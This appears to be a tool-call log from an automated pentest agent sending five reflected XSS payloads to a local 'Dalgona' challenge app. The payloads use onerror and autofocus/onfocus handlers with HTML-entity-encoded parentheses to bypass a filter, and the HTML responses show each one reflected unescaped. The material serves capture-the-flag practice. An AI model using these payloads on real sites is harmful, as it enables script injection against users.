# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: charcode_and_autofocus_payload
- **Call ID**: 3KlUb5RFuKB0cZnq7fxmhUGyTJy

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32833
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
paths: |-
    /page?name=x%22%20onerror%3Dalert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B%3B%2F%2F
    /page?name=x%22%20autofocus%20onfocus%3Dalert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B%20x%3D%22%2F%2F
    /page?name=x%22%20onerror%3Dalert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B%2F%2F
    /page?name=x%22%20autofocus%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20x%3D%22%2F%2F
    /page?name=x%22%20autofocus%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20x%3D%22
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /page?name=x%22%20onerror%3Dalert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B%3B%2F%2F -> Status: 200, Size: 962 bytes
[info] [4/5] /page?name=x%22%20autofocus%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20x%3D%22%2F%2F -> Status: 200, Size: 943 bytes
[info] [3/5] /page?name=x%22%20onerror%3Dalert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B%2F%2F -> Status: 200, Size: 961 bytes
[info] [5/5] /page?name=x%22%20autofocus%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20x%3D%22 -> Status: 200, Size: 941 bytes
[info] [2/5] /page?name=x%22%20autofocus%20onfocus%3Dalert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B%20x%3D%22%2F%2F -> Status: 200, Size: 975 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1641199125.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=x%22%20onerror%3Dalert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B%3B%2F%2F
Status: 200
Size: 962 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:21:57 GMT
Content-Length: 962


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=alert&#40;String.fromCharCode&#40;88,83,83&#41;&#41;;//">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=x%22%20autofocus%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20x%3D%22%2F%2F
Status: 200
Size: 943 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:21:57 GMT
Content-Length: 943


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" autofocus onfocus=alert&#40;'XSS'&#41; x="//">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=x%22%20onerror%3Dalert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B%2F%2F
Status: 200
Size: 961 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:21:57 GMT
Content-Length: 961


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror=alert&#40;String.fromCharCode&#40;88,83,83&#41;&#41;//">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=x%22%20autofocus%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20x%3D%22
Status: 200
Size: 941 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:21:57 GMT
Content-Length: 941


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" autofocus onfocus=alert&#40;'XSS'&#41; x="">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=x%22%20autofocus%20onfocus%3Dalert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B%20x%3D%22%2F%2F
Status: 200
Size: 975 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:21:57 GMT
Content-Length: 975


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" autofocus onfocus=alert&#40;String.fromCharCode&#40;88,83,83&#41;&#41; x="//">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=x%22%20onerror%3Dalert%26%2340%3BS...   200      962       
[info] 4      /page?name=x%22%20autofocus%20onfocus%3Dalert...   200      943       
[info] 3      /page?name=x%22%20onerror%3Dalert%26%2340%3BS...   200      961       
[info] 5      /page?name=x%22%20autofocus%20onfocus%3Dalert...   200      941       
[info] 2      /page?name=x%22%20autofocus%20onfocus%3Dalert...   200      975       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
